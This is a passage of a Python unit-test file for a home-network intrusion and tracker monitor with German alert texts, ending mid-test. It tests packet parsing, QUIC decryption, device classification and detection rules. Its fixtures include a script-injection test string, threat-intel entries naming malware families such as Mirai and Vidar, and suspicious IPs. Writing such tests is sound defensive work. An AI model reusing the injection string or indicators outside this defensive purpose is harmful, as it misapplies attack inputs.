import contextlib
import copy
import email
import email.policy
import io
import json
import os
import socket
import struct
import tempfile
import threading
import time
import unittest
from unittest import mock
import urllib.error
import urllib.request

from cyberhomeguard import config, i18n, names, net, packets as P, payload, probe, quic, sim
from cyberhomeguard.app import App
from cyberhomeguard.module import dns as dnsmod
from cyberhomeguard.module.fritzbox import login_response
from cyberhomeguard.behaviour import rhythm
from cyberhomeguard.module import lists as listsmod
from cyberhomeguard.policy import UI as UI_WHO, PolicyError
from cyberhomeguard.app import render_ref
from cyberhomeguard.i18n import label, ref, render
from cyberhomeguard.module.adguard import MARK
from cyberhomeguard.threats import parse
from tests import mocks

T0 = time.time() - 30 * 86400
TV = bytes([2, 0, 0, 0, 1, 60])


def make(modules=None, **general):
    cfg = copy.deepcopy(config.DEFAULTS)
    cfg["general"].update(data_dir=tempfile.mkdtemp(), report="off", language="de", update_check=False)
    cfg["general"].update(general)
    cfg["module"] = modules or {}
    cfg["web"].update(port=0, listen="127.0.0.1")
    return App(cfg, ":memory:")


def de(stored):
    """Stored message rendered in German; the assertions are written against the German texts."""
    return render(stored, "de")


def de_ref(ref):
    return render_ref(ref, "de")


def wait(fn, secs=8):
    end = time.time() + secs
    while time.time() < end:
        if v := fn():
            return v
        time.sleep(.05)
    raise AssertionError("timed out")


class Fake:
    name, title, ready, status, alert, report = "fake", "Fake", True, "ok", None, None

    def __init__(self, fail=False):
        self.calls, self.fail = [], fail

    def abilities(self):
        return []

    def block_device(self, dev, on):
        if self.fail:
            raise OSError("Router weg")
        self.calls.append((dev["ip4"], None, on))

    def block_domain(self, dev, domain, on):
        self.calls.append((dev["ip4"], domain, on))


def with_fake(app, **kw):
    f = Fake(**kw)
    app.policy.set_device_block(True)
    app.modules.append(f)
    return f


class Packets(unittest.TestCase):
    def test_pcap_formats(self):
        pk = sim.udp(TV, sim.ROUTER, "192.168.178.60", 5000, "8.8.8.8", 53, sim.dns_query("a.de"))
        for modified in (False, True):
            r = P.PcapReader(io.BytesIO(sim.pcap([(1000.5, pk)] * 3, modified=modified)).read, chunk=7)
            got = list(r)
            self.assertEqual((len(got), got[0][0], got[0][1]), (3, 1000.5, pk))
        with self.assertRaises(P.PcapError):
            P.PcapReader(io.BytesIO(b"<html>" + b" " * 50).read)

    def test_ipv6_vlan_raw(self):
        pk = sim.udp(TV, sim.ROUTER, "2003:a::5", 5000, "2001:4860:4860::8888", 443, b"x")
        self.assertEqual(P.parse(1, pk)[2:5], (17, 5000, 443))
        self.assertEqual(P.parse(1, pk[:12] + b"\x81\x00\x00\x07" + pk[12:])[2:5], (17, 5000, 443))
        self.assertEqual(P.parse(101, pk[14:])[2:5], (17, 5000, 443))

    def test_sni_split_and_garbage(self):
        h = sim.client_hello("www.example.com", 1300)
        self.assertIs(P.tls_sni(h[:900]), P.INCOMPLETE)
        self.assertEqual(P.tls_sni(h), "www.example.com")
        self.assertIsNone(P.tls_sni(b"\x17\x03\x03\x00\x10" + b"a" * 16))
        self.assertIsNone(P.clean_host(b"<script>alert(1)</script>.de"))

    def test_fuzz(self):
        import random
        r = random.Random(1)
        base = [sim.udp(TV, sim.ROUTER, "192.168.178.60", 53, "192.168.178.61", 53, sim.dns_reply("x.example.org", ["1.2.3.4"])),
                sim.tcp(TV, sim.ROUTER, "192.168.178.60", 5, "1.2.3.4", 443, sim.client_hello("a.example.org", 50))]
        app = make()
        for _ in range(30000):
            b = bytearray(r.choice(base)[:r.randrange(1, 260)])
            for _ in range(r.randrange(6)):
                b[r.randrange(len(b))] = r.randrange(256)
            app.engine.packet(T0, bytes(b), len(b), r.choice([1, 1, 1, 101, 113]))
        app.engine.flush(T0 + 20)

    def test_dns_loop(self):
        msg = b"\0\7\x81\x80\0\1\0\0\0\0\0\0\xc0\x0c\0\1\0\1"
        self.assertIsNone(P.parse_dns(msg))


class Quic(unittest.TestCase):
    def initial(self, frags, pn=2):
        """Encrypt an Initial packet like a client (empty tag, it is not checked)."""
        dcid = bytes.fromhex("8394c8f03e515708")
        key, iv, hp = quic.keys(1, dcid)
        plain = b"\x01" + b"".join(b"\x06" + struct.pack(">HH", 0x4000 | o, 0x4000 | len(d)) + d for o, d in frags) + b"\0" * 60
        body = quic.ctr(key, (int.from_bytes(iv, "big") ^ pn).to_bytes(12, "big"), plain) + b"\0" * 16
        head = bytearray(b"\xc3\0\0\0\1\x08" + dcid + b"\0\0" + struct.pack(">H", 0x4000 | 4 + len(body)) + struct.pack(">I", pn))
        mask = quic.encrypt_block(hp, body[:16])
        head[0] ^= mask[0] & 15
        for i in range(4):
            head[-4 + i] ^= mask[1 + i]
        return bytes(head) + body

    def test_published_vectors(self):
        w = quic.expand(bytes(range(16)))  # FIPS 197, appendix C.1
        self.assertEqual(quic.encrypt_block(w, bytes.fromhex("00112233445566778899aabbccddeeff")).hex(),
                         "69c4e0d86a7b0430d8cdb78070b4c55a")
        key, iv, hp = quic.keys(1, bytes.fromhex("8394c8f03e515708"))  # RFC 9001, appendix A.1
        self.assertEqual(key, quic.expand(bytes.fromhex("1f369613dd76d5467730efcbe3b1a22d")))
        self.assertEqual(iv.hex(), "fa044b2f42a3fd3b46fb255c")
        self.assertEqual(hp, quic.expand(bytes.fromhex("9f50449e04a0e810283a1e9933adedd2")))
        sample = bytes.fromhex("d1b1c98dd7689fb8ec11d242b123dc9b")  # RFC 9001, appendix A.2
        self.assertEqual(quic.encrypt_block(hp, sample)[:5].hex(), "437b9aec36")

    def test_shuffled_over_two_packets(self):
        hello = sim.client_hello("www.youtube.com", 1300)[5:]
        app = make()
        a = self.initial([(800, hello[800:1100]), (0, hello[:300])])
        b = self.initial([(1100, hello[1100:]), (300, hello[300:800])], 3)
        for x in (a, b):
            app.engine.packet(T0, sim.udp(TV, sim.ROUTER, "192.168.178.60", 5555, "142.250.1.1", 443, x), len(x), 1)
        app.engine.flush(T0 + 1)
        self.assertEqual(app.store.one("SELECT host FROM target")["host"], "www.youtube.com")


class Names(unittest.TestCase):
    def test_names(self):
        self.assertEqual(names.normalize("r3---sn-4g5e6nsz.googlevideo.com"), "*.googlevideo.com")
        self.assertEqual(names.normalize("acr-eu-prd.samsungcloud.tv"), "acr-eu-prd.samsungcloud.tv")
        self.assertEqual(names.base_domain("a.b.co.uk"), "b.co.uk")
        self.assertEqual(names.base_domain("10.2.3.4"), "10.2.3.4")
        self.assertTrue(names.matches("x.samsungacr.com", names.TRACKERS))
        self.assertFalse(names.matches("notsamsungacr.com", names.TRACKERS))


class Categories(unittest.TestCase):
    def setUp(self):
        self.app = make(learn_days=1)

    def add(self, mac, name=None, last=60):
        self.app.registry.update_hosts([{"ip": f"192.168.178.{last}", "mac": mac, "name": name}])
        return self.app.registry.lookup(f"192.168.178.{last}", T0)

    def talked(self, dev, hosts, days=2):
        from cyberhomeguard.store import local_day
        for day in range(days):
            for h in hosts:
                self.app.store.x("INSERT OR IGNORE INTO target(day,device_id,host) VALUES(?,?,?)", local_day(T0) - day, dev, h)
        self.app.registry.classify(dev, T0)

    def found(self, dev):
        d = self.app.store.one("SELECT category, category_by FROM device WHERE id=?", dev)
        return d["category"], d["category_by"]

    def test_names(self):
        from cyberhomeguard.devices import by_name
        for want, names_ in {
                "tv": ("Samsung-TV", "[LG] webOS TV OLED55C1", "SamsungTV", "Fernseher Küche", "AFTMM"),
                "camera": ("Reolink-E1", "Tapo_C200", "Türklingel", "ESP32-CAM", "Babyphone"),
                "phone": ("Annas-iPhone", "Mamas-S21", "SM-G991B", "Galaxy-Tab-S8", "Noahs-iPhone"),
                "iot": ("WLED-TV-Backlight", "Worx-Landroid", "SwitchBot-Hub", "Geschirrspüler Bosch", "HP-LaserJet", "echodot"),
                "server": ("Home Assistant", "Mein-NAS", "raspberrypi"),
                "network": ("fritz.repeater", "TP-Link-Switch", "Switch-Keller"),
                "computer": ("Jonas-PC", "Annas-MBP", "Noah-PC", "DESKTOP-AB12CD"),
                "unknown": ("Nintendo Switch", "PS5"),
                None: ("PC-192-168-178-21", "Ananas", "Huey", "Jonas", "Ernest", "", None)}.items():
            for name in names_:
                self.assertEqual(by_name(name), want, name)

    def test_vendor(self):
        from cyberhomeguard import devices
        self.assertEqual(self.found(self.add("ec:71:db:11:22:33")), ("camera", "vendor"))
        self.assertEqual(self.found(self.add("24:0a:c4:11:22:33", "Laptop", 61)), ("computer", "name"))  # name first
        self.assertIsNone(devices.vendor("02:00:00:00:01:3c"))
        listed = set(devices._prefixes().values())
        self.assertLessEqual({*devices._VENDORS, *devices._MOSTLY, *devices._CONSOLES}, listed)
        nintendo = next(p for p, v in devices._prefixes().items() if v == "Nintendo" and len(p) == 6)
        mac = ":".join(nintendo[i:i + 2] for i in (0, 2, 4)) + ":01:02:03"
        self.assertEqual(self.found(self.add(mac, "Switch", 62)), ("unknown", None))
        self.assertEqual(self.found(self.add("ec:71:db:11:22:34", "PC-192-168-178-63", 63)), ("camera", "vendor"))

    def test_traffic(self):
        dev = self.add("00:00:5e:00:01:01", "Wohnzimmer")
        self.talked(dev, ["de.lgtvsdp.com", "netflix.com"], days=1)
        self.assertEqual(self.found(dev), ("unknown", None))  # once is no proof
        self.talked(dev, ["de.lgtvsdp.com", "netflix.com"])
        self.assertEqual(self.found(dev), ("tv", "traffic"))
        self.app.store.x("DELETE FROM target")  # switched off for weeks: stays what it is
        self.app.registry.classify(dev, T0)
        self.assertEqual(self.found(dev), ("tv", "traffic"))

    def test_traffic_of_a_phone_with_apps(self):
        """An app for the camera must not turn content analysis on for a phone."""
        many = [f"site{i}.example{i}.com" for i in range(40)]
        dev = self.add("00:00:5e:00:01:02", "Anna")
        self.talked(dev, ["p2p.reolink.com", *many])
        self.assertEqual(self.found(dev), ("unknown", None))
        private = self.add("02:00:00:00:01:3d", "Tim", 61)
        self.talked(private, ["p2p.reolink.com"])
        self.assertEqual(self.found(private), ("unknown", None))
        # first few providers, later many: the conclusion is withdrawn
        dev = self.add("00:00:5e:00:01:03", "Eva", 62)
        self.talked(dev, ["p2p.reolink.com"])
        self.assertEqual(self.found(dev), ("camera", "traffic"))
        self.talked(dev, many)
        self.assertEqual(self.found(dev), ("unknown", None))

    def test_chosen_by_hand_and_back(self):
        from cyberhomeguard.web import Api
        api = Api(self.app)
        dev = self.add("ec:71:db:11:22:33")
        api.post_device({"id": dev, "category": "server"})
        self.app.registry.classify_all()
        self.assertEqual(self.found(dev), ("server", None))
        api.post_device({"id": dev, "category": "auto"})
        self.assertEqual(self.found(dev), ("camera", "vendor"))
        api.post_device({"id": dev, "name": "Drucker"})
        self.assertEqual(self.found(dev), ("iot", "name"))
        self.assertEqual(api.get_device({"id": dev})["device"]["vendor"], "Reolink")

    def test_database_from_before(self):
        import tempfile
        from cyberhomeguard.store import Store
        with tempfile.TemporaryDirectory() as d:
            s = Store(d + "/x.db")
            s.x("ALTER TABLE device DROP COLUMN category_by")
            s.x("INSERT INTO device(key,hostname,category) VALUES('ip:1','PC-192-168-178-21','computer')")
            s.db.close()
            s = Store(d + "/x.db")
            self.app.registry.store = s
            self.app.registry.classify_all()
            self.assertEqual(s.one("SELECT category FROM device")["category"], "unknown")
            s.db.close()


class Detection(unittest.TestCase):
    def setUp(self):
        self.app = make(learn_days=1)
        self.app.registry.update_hosts([{"ip": "192.168.178.60", "mac": "02:00:00:00:01:3c", "name": "Samsung-TV"}])
        self.w = sim.World(self.app.engine)

    def step(self, ts, *a, **k):
        self.w.talk(ts, 60, *a, **k)
        self.app.engine.flush(ts + 10)

    def alerts(self):
        return [(a["rule"], a["domain"]) for a in self.app.store.q("SELECT * FROM alert ORDER BY id")]

    def test_volume_and_names(self):
        self.step(T0, "video.netflix.com", 100, 2)
        t = self.app.store.one("SELECT * FROM target")
        self.assertEqual(t["host"], "video.netflix.com")
        self.assertAlmostEqual(t["down"] / 1e6, 100, 0)
        self.assertEqual(self.app.store.one("SELECT category FROM device")["category"], "tv")

    def test_learning_then_new_target(self):
        self.step(T0, "netflix.com", 1, 1)
        self.step(T0 + 600, "arte.tv", 1, 1)
        self.assertEqual(self.alerts(), [])
        self.step(T0 + 2 * 86400, "cdn.arte.tv", 1, 1)
        self.assertEqual(self.alerts(), [])
        self.step(T0 + 2 * 86400 + 60, "neu.example.org", 1, 1)
        self.assertEqual(self.alerts(), [("new_target", "example.org")])
        self.step(T0 + 2 * 86400 + 120, "neu.example.org", 1, 1)
        self.assertEqual(len(self.alerts()), 1)

    def test_new_targets_are_no_news_where_people_surf(self):
        # Reported: every visited site gave an alert for the iPhone and another one for the FRITZ!Box, which asks for it
        self.app.store.set("values", {"categories": ["phone", "computer", "network", "tv"]})
        self.step(T0, "netflix.com", 1, 1)
        for i, category in enumerate(("phone", "computer", "network", "tv")):
            self.app.store.x("UPDATE device SET category=?, category_manual=1", category)
            self.step(T0 + 2 * 86400 + i * 60, f"site{i}.example{i}.org", 1, 1)
        self.assertEqual(self.alerts(), [("new_target", "example3.org")])
        self.assertEqual(self.app.store.one("SELECT count(*) n FROM baseline")["n"], 5)  # still remembered
        self.app.store.x("UPDATE device SET category='phone', strict=1")
        self.step(T0 + 3 * 86400, "strict.example9.org", 1, 1)
        self.assertEqual(self.alerts()[1:], [("strict_list", "example9.org")])

    def test_tracker_dns_bypass_upload_ip(self):
        self.step(T0, "netflix.com", 1, 1)
        late = T0 + 3 * 86400
        self.step(late, "acr-eu-prd.samsungcloud.tv", 1, 1)
        self.step(late + 60, "dns.google", 1, 1, target="8.8.8.8")
        self.step(late + 120, "netflix.com", 1, 200)
        self.step(late + 180, "", 1, 1, ask=False, target="93.184.1.1", port=8883)
        self.assertEqual({r for r, _ in self.alerts()}, {"tracker", "dns_bypass", "upload", "ip_without_dns"})

    def test_foreign_dns_does_not_count_as_seen(self):
        """On interface 2-0 only DNS to the outside is visible; that says nothing about the DNS in the house."""
        self.step(T0, "", 1, 1, ask=False, target="93.184.1.1")
        late = T0 + 3 * 86400
        for a, b, s, d, m in ((TV, sim.ROUTER, 5000, 53, sim.dns_query("a.de")), (sim.ROUTER, TV, 53, 5000, sim.dns_reply("a.de", ["93.9.9.9"]))):
            src, dst = ("192.168.178.60", "8.8.8.8") if a == TV else ("8.8.8.8", "192.168.178.60")
            pk = sim.udp(a, b, src, s, dst, d, m)
            self.app.engine.packet(late, pk, len(pk), 1)
        self.step(late, "", 1, 1, ask=False, target="93.184.2.2", port=8883)
        self.assertNotIn("ip_without_dns", {r for r, _ in self.alerts()})

    def test_strict_list(self):
        self.step(T0, "netflix.com", 1, 1)
        self.app.store.x("UPDATE device SET strict=1, learn_until=?", T0 + 60)
        self.step(T0 + 120, "evil.example.org", 1, 1)
        self.step(T0 + 180, "netflix.com", 1, 1)
        self.assertEqual(self.alerts(), [("strict_list", "example.org")])

    def test_incoming_is_one_target(self):
        for i in range(5):
            self.app.engine.packet(T0, sim.tcp(sim.ROUTER, TV, f"93.1.1.{i + 1}", 50000 + i, "192.168.178.60", 8080, flags=2), 60, 1)
        self.app.engine.flush(T0 + 10)
        self.assertEqual([t["host"] for t in self.app.store.q("SELECT host FROM target")], ["~inbound|8080"])

    def test_ipv6_without_own_ipv6(self):
        """The container has no IPv6, the devices do: map them anyway via the router's MAC."""
        e, me, far = self.app.engine, "2003:c1:700:1::60", "2a00:1450::1"
        self.app.nets.v6 = []
        self.step(T0, "netflix.com", 1, 1)
        for i in range(3):
            e.packet(T0 + 60, sim.tcp(sim.ROUTER, TV, far, 443, me, 6), 3_000_000, 1)
            e.packet(T0 + 60, sim.tcp(TV, sim.ROUTER, me, 6, far, 443, sim.client_hello("www.youtube.com")), 600, 1)
        e.packet(T0 + 60, sim.udp(TV, sim.ROUTER, me, 7, "2001:4860:4860::8888", 53, sim.dns_query("x.example.org")), 90, 1)
        e.flush(T0 + 70)
        t = self.app.store.one("SELECT * FROM target WHERE host='www.youtube.com'")
        self.assertEqual((t["down"], t["up"]), (9_000_000, 1800))
        self.assertEqual(self.app.store.one("SELECT count(*) n FROM device")["n"], 1)
        self.assertEqual(self.app.store.one("SELECT count(*) n FROM target WHERE host='x.example.org'")["n"], 1)

    def test_ip_only_device_gets_merged(self):
        reg = self.app.registry
        a = reg.lookup("192.168.178.99", T0)
        self.assertIsNone(a)
        a = reg.lookup("192.168.178.99", T0 + 100)
        self.app.store.x("INSERT INTO traffic(hour,device_id,up,down,conns) VALUES(5,?,10,20,1)", a)
        reg.saw_mac("192.168.178.99", "02:00:00:00:00:99")
        b = reg.lookup("192.168.178.99", T0 + 200)
        self.assertNotEqual(a, b)
        self.assertEqual(self.app.store.one("SELECT up FROM traffic WHERE device_id=?", b)["up"], 10)
        self.assertIsNone(self.app.store.one("SELECT 1 FROM device WHERE id=?", a))

    def test_dhcp_reuse_keeps_devices_apart(self):
        self.step(T0, "netflix.com", 1, 1)
        other = bytes([2, 0, 0, 0, 9, 9])
        self.app.engine.packet(T0 + 60, sim.tcp(other, sim.ROUTER, "192.168.178.60", 1, "93.1.1.1", 443, flags=2), 60, 1)
        self.app.engine.flush(T0 + 80)
        self.assertEqual(self.app.store.one("SELECT count(*) n FROM device")["n"], 2)


class Threats(unittest.TestCase):
    def setUp(self):
        self.app = make(learn_days=14)
        self.app.registry.update_hosts([{"ip": "192.168.178.60", "mac": "02:00:00:00:01:3c", "name": "Samsung-TV"}])
        t = self.app.threats
        t.replace(parse("d", "Domains", "domains", ["# Kopf", "evil.example", "*.boese.example", "kaputt", ""]))
        t.replace(parse("i", "IPs", "ips", ["45.9.9.9", "192.168.1.1", "8.8.8.8", "quatsch"]))
        t.replace(parse("n", "Netze", "nets", [
            '{"cidr":"91.200.0.0/22","sblid":"SBL1","rir":"ripencc"}', '{"cidr":"2a0e:b100::/29","sblid":"SBL2"}',
            '{"cidr":"0.0.0.0/0"}', '{"type":"metadata","timestamp":1,"copyright":"(c)"}']))
        t.replace(parse("f", "ThreatFox", "threatfox", ["ip\t45.7.7.7:4444\tMirai", "domain\tc2.example.net\tVidar"]))
        self.w = sim.World(self.app.engine)

    def step(self, ts, *a, **k):
        self.w.talk(ts, 60, *a, **k)
        self.app.engine.flush(ts + 10)

    def alerts(self, *rules):
        return [(a["rule"], a["domain"]) for a in self.app.store.q("SELECT * FROM alert ORDER BY id") if not rules or a["rule"] in rules]

    def test_matching(self):
        t = self.app.threats
        self.assertEqual(t.host("a.b.evil.example"), ("Domains", "evil.example"))
        self.assertEqual(t.host("x.boese.example")[1], "boese.example")
        self.assertEqual(t.host("c2.example.net")[0], "ThreatFox (Vidar)")
        for ok in ("notevil.example", "example", "example.net", "kaputt", "1.2.3.4", "~inbound|80"):
            self.assertIsNone(t.host(ok), ok)
        self.assertEqual(t.ip("45.7.7.7", 4444), ("ThreatFox (Mirai)", True))
        self.assertIsNone(t.ip("45.7.7.7", 443))
        self.assertEqual(t.ip("91.200.3.255"), ("Netze", False))
        self.assertEqual(t.ip("2a0e:b107::1"), ("Netze", False))
        for ok in ("91.200.4.0", "91.199.255.255", "8.8.8.8", "192.168.1.1", "2a0e:b0ff::1"):
            self.assertIsNone(t.ip(ok), ok)

    def test_hits_alert_during_learning(self):
        self.step(T0, "x8f3k2m9q1.evil.example", 1, 1)  # a random name must not be shortened before matching
        self.step(T0 + 60, "", 1, 1, ask=False, target="45.7.7.7", port=4444)
        self.step(T0 + 120, "cdn.example.org", 1, 1, target="91.200.1.1")
        self.assertEqual(self.alerts(), [("threat", "x8f3k2m9q1.evil.example"), ("threat", "45.7.7.7"),
                                         ("suspicious_ip", "91.200.1.1")])

    def stopped(self):
        return [(r["domain"], r["n"]) for r in self.app.store.q("SELECT domain, sum(n) n FROM blocked_hit GROUP BY domain")]

    def test_blocked_lookup_only_counts(self):
        self.step(T0, "netflix.com", 1, 1)
        self.app.engine.on_dns(T0 + 60, "192.168.178.60", "evil.example", [], blocked=True)  # AdGuard: blocked
        self.app.engine.flush(T0 + 70)
        self.assertEqual(self.alerts("threat"), [])
        self.assertEqual(self.stopped(), [("evil.example", 1)])
        self.app.store.set("values", {"report_blocked": True})
        self.app.engine.on_dns(T0 + 80, "192.168.178.60", "evil.example", [], blocked=True)
        self.app.engine.flush(T0 + 90)
        self.assertIn("Wurde gesperrt", de(self.app.store.one("SELECT * FROM alert WHERE rule='threat'")["text"]))

    def test_sinkhole_answers_count_as_blocked(self):
        for i, (ips, rcode) in enumerate(((["0.0.0.0"], 0), (["::"], 0), ([], 3), ([], 5))):
            self.app.engine.on_dns(T0 + i, "192.168.178.60", f"evil{i}.evil.example", ips, rcode=rcode)
        self.app.engine.flush(T0 + 10)
        self.assertEqual(self.alerts("threat"), [])
        self.assertEqual(len(self.stopped()), 4)

    def test_late_adguard_log_wins_over_capture(self):
        # the capture only sees the query; AdGuard's log with "blocked" only arrives 20 s later
        self.app.engine.on_dns(T0, "192.168.178.60", "evil.example", [], house=False)
        self.app.engine.flush(T0 + 5)
        self.assertEqual(self.alerts("threat"), [])  # still waiting
        self.app.engine.on_dns(T0 + 1, "192.168.178.1", "evil.example", [], blocked=True)  # the client is the FRITZ!Box
        self.app.engine.flush(T0 + 25)
        self.app.engine.flush(T0 + 120)
        self.assertEqual(self.alerts("threat"), [])
        self.assertEqual(self.stopped(), [("evil.example", 2)])

    def test_resolved_lookup_alerts_right_away(self):
        self.app.engine.on_dns(T0, "192.168.178.60", "evil.example", ["93.184.216.34"])
        self.app.engine.flush(T0 + 5)  # a usable address: contact was possible, no need to wait for AdGuard
        self.assertEqual(self.alerts("threat"), [("threat", "evil.example")])

    def test_connection_alerts_even_if_lookup_was_blocked(self):
        self.app.engine.on_dns(T0, "192.168.178.60", "evil.example", ["0.0.0.0"])
        self.step(T0 + 10, "evil.example", 1, 1)  # connection anyway, e.g. after a lookup past AdGuard
        self.app.engine.flush(T0 + 100)
        self.assertEqual(self.alerts("threat"), [("threat", "evil.example")])

    def test_persistent_blocked_attempts_hint(self):
        self.app.store.x("UPDATE device SET category='tv'")
        noon = time.mktime(time.localtime(T0)[:3] + (12, 0, 0, 0, 0, -1))  # counted per day: not across midnight
        for i in range(35):
            self.app.engine.on_dns(noon + i * 60, "192.168.178.60", "evil.example", [], blocked=True)
            self.app.engine.flush(noon + i * 60 + 1)
        rows = self.alerts("threat_blocked")
        self.assertEqual(len(rows), 1)
        self.assertEqual(self.alerts("threat"), [])

    def test_flood_of_listed_ips_is_capped(self):
        for i in range(40):
            self.w.talk(T0 + i, 60, "", 0, 0, ask=False, target=f"91.200.1.{i + 1}", port=6881)
        self.app.engine.flush(T0 + 60)
        self.assertLessEqual(len(self.alerts("suspicious_ip")), 40)
        n = len(self.alerts("suspicious_ip"))
        self.assertEqual(n, 10)

    def test_empty_answers_are_no_contact(self):
        # AdGuard answers blocked HTTPS lookups (type 65) with an empty NOERROR, the A lookup with 0.0.0.0
        self.app.engine.on_dns(T0, "192.168.178.60", "evil.example", [])
        self.app.engine.on_dns(T0 + 1, "192.168.178.60", "evil.example", ["0.0.0.0"])
        self.app.engine.flush(T0 + 100)
        self.assertEqual(self.alerts("threat"), [])
        self.assertEqual(self.stopped(), [("evil.example", 2)])

    def test_question_waits_for_the_answer(self):
        for answer, alert in ((["0.0.0.0"], []), (["93.184.216.34"], [("threat", "evil.example")])):
            self.app.store.x("DELETE FROM alert")
            self.app.engine.on_dns(T0, "192.168.178.60", "evil.example", [], house=False, answer=False)
            self.app.engine.flush(T0 + 2)
            self.app.engine.on_dns(T0 + 1, "192.168.178.60", "evil.example", answer)
            self.app.engine.flush(T0 + 100)
            self.assertEqual(self.alerts("threat"), alert, answer)

    def test_look_back_ignores_lookups_without_contact(self):
        self.app.engine.on_dns(T0, "192.168.178.60", "nur-abfrage.example", [])  # e.g. HTTPS type, empty answer
        self.app.engine.flush(T0 + 10)
        self.app.threats.replace(parse("new", "Neu", "domains", ["nur-abfrage.example"]))
        listsmod.Lists("threats", {}, self.app).look_back()
        self.assertEqual(self.alerts("threat"), [])

    def test_look_back_once_and_exception(self):
        self.step(T0, "alt.spaeter-boese.example", 1, 1)
        self.app.threats.replace(parse("new", "Neu", "domains", ["spaeter-boese.example"]))
        m = listsmod.Lists("threats", {}, self.app)
        m.look_back()
        m.look_back()
        self.assertEqual(self.alerts(), [("threat", "alt.spaeter-boese.example")])
        self.app.threats.set_ignore({"spaeter-boese.example"})
        self.assertIsNone(self.app.threats.host("alt.spaeter-boese.example"))

    def test_download(self):
        pages = {"/a": "eins.example\n" * 1 + "\n".join(f"d{i}.example" for i in range(500))}

        class H(mocks.Quiet):
            def do_GET(self):
                self.out(pages["/a"], ctype="text/plain") if pages["/a"] else self.out("weg", 500)
        srv = mocks.serve(H)
        m = listsmod.Lists("b", {"sources": [["a", "Liste", "domains", f"http://127.0.0.1:{srv.server_address[1]}/a"]]}, self.app)
        import os
        os.makedirs(m.dir)
        self.assertTrue(m._fetch(*m.sources[0]))
        for bad in ("", "<html>Wartung</html>", "nur.example"):
            pages["/a"] = bad
            self.assertFalse(m._fetch(*m.sources[0]))
        self.assertEqual(len(self.app.threats.sources["a"]), 501)
        m._status()
        self.assertIn("Nicht geladen", de_ref(m.status))

    def test_threatfox_format(self):
        rows = [{"ioc": "1.2.3.4:80", "ioc_type": "ip:port", "confidence_level": 100, "malware_printable": "Mirai\n"},
                {"ioc": "x.example", "ioc_type": "domain", "confidence_level": 50},
                {"ioc": "http://y.example/a", "ioc_type": "url", "confidence_level": 100}]
        self.assertEqual(listsmod.threatfox_lines({"query_status": "ok", "data": rows}), "ip\t1.2.3.4:80\tMirai\n")
        with self.assertRaises(ValueError):
            listsmod.threatfox_lines({"query_status": "unknown_auth_key"})

    def test_rhythm(self):
        import random
        r = random.Random(2)
        self.assertAlmostEqual(rhythm([i * 300 + r.uniform(-8, 8) for i in range(20)]), 300, delta=10)
        self.assertIsNone(rhythm([r.uniform(0, 20000) for _ in range(40)]))
        self.assertIsNone(rhythm([i * 60 for i in range(8)]))
        self.assertIsNone(rhythm([i * 3 for i in range(40)]))

    def test_beacon_only_for_unfamiliar_targets(self):
        self.app.store.x("UPDATE device SET learn_until=0")
        self.step(T0, "netflix.com", 1, 1)
        self.app.store.x("UPDATE device SET learn_until=?", T0 + 60)
        for i in range(1, 20):
            self.w.talk(T0 + i * 300, 60, "netflix.com", 0, 0)
            self.w.talk(T0 + i * 300, 60, "neu.example.org", 0, 0)
            self.app.engine.flush(T0 + i * 300 + 20)
        self.assertEqual(self.alerts("beacon"), [("beacon", "example.org")])

    def test_proxy_dga_and_worm(self):
        e = self.app.engine
        self.step(T0, "netflix.com", 1, 1)
        hour = (T0 // 3600 + 1) * 3600
        for i in range(160):
            self.w.talk(hour + i, 60, f"s{i}.example.org", 0, 0)
        for i in range(30):
            e.on_dns(hour + i, "192.168.178.60", f"qx{i}zk.example{i}.com", [], rcode=3)
            e.on_dns(hour + i, "192.168.178.60", "immer-gleich.example.com", [], rcode=3)
        self.w.talk(hour, 60, "", 0, 0, ask=False, target="93.1.1.7", port=23)
        e.flush(hour + 200)
        self.assertEqual({r for r, _ in self.alerts("many_targets", "random_names", "worm_port")},
                         {"many_targets", "random_names", "worm_port"})


class Direction(unittest.TestCase):
    NAS = bytes([2, 0, 0, 0, 1, 10])

    def setUp(self):
        self.app = make()
        self.app.registry.update_hosts([{"ip": "192.168.178.10", "mac": "02:00:00:00:01:0a", "name": "DiskStation"}])
        self.app.threats.replace(parse("i", "HaGeZi TIF IPs", "ips", ["45.148.10.122", "77.90.185.243"]))
        self.ts = T0

    def pkt(self, out, lport, remote, rport, flags=0x10, data=b"", proto="tcp", ip="192.168.178.10"):
        a, b = (self.NAS, sim.ROUTER) if out else (sim.ROUTER, self.NAS)
        src, sp, dst, dp = (ip, lport, remote, rport) if out else (remote, rport, ip, lport)
        p = sim.udp(a, b, src, sp, dst, dp, data) if proto == "udp" else sim.tcp(a, b, src, sp, dst, dp, data, flags)
        self.app.engine.packet(self.ts, p, len(p), 1)

    def flush(self):
        self.ts += 30
        self.app.engine.flush(self.ts)

    def alerts(self):
        return [(a["rule"], de(a["text"])) for a in self.app.store.q("SELECT * FROM alert ORDER BY id")]

    def test_scan_on_closed_port_is_silent(self):
        self.pkt(False, 5001, "45.148.10.122", 55654, 0x02)
        self.pkt(True, 5001, "45.148.10.122", 55654, 0x14)  # RST
        self.flush()
        self.assertEqual(self.alerts(), [])
        self.assertEqual(self.app.store.one("SELECT host FROM target")["host"], "~inbound|5001")

    def test_accepted_from_outside(self):
        for i in range(2):
            self.pkt(False, 5001, "45.148.10.122", 55654 + i, 0x02)
            self.pkt(True, 5001, "45.148.10.122", 55654 + i, 0x12)
            self.flush()
        rules = [r for r, _ in self.alerts()]
        self.assertEqual(sorted(rules), ["reachable", "suspicious_ip"])
        self.assertIn("von außen mit Port 5001", dict(self.alerts())["suspicious_ip"])

    def test_router_reset_is_no_connection(self):
        # Real capture: port forwarding lets the SYN in, the device answers, but its internet access is blocked in the
        # FRITZ!Box. The box resets the connection itself (TTL 63, 0.05 ms later); the scanner never got an answer.
        a, b = (sim.ROUTER, self.NAS)
        for i in range(2):
            self.pkt(False, 21117, "45.148.10.122", 20540 + i, 0x02)
            self.pkt(True, 21117, "45.148.10.122", 20540 + i, 0x12)
            p = sim.tcp(a, b, "45.148.10.122", 20540 + i, "192.168.178.10", 21117, b"", 0x04, ttl=63)
            self.app.engine.packet(self.ts, p, len(p), 1)
            self.flush()
        self.assertEqual(self.alerts(), [])
        # The same from a scanner that resets itself (TTL as in its SYN): the port is reachable from outside
        self.pkt(False, 21117, "45.148.10.122", 20600, 0x02)
        self.pkt(True, 21117, "45.148.10.122", 20600, 0x12)
        self.pkt(False, 21117, "45.148.10.122", 20600, 0x04)
        self.flush()
        self.assertEqual(sorted(r for r, _ in self.alerts()), ["reachable", "suspicious_ip"])

    def test_device_without_internet_does_not_accept(self):
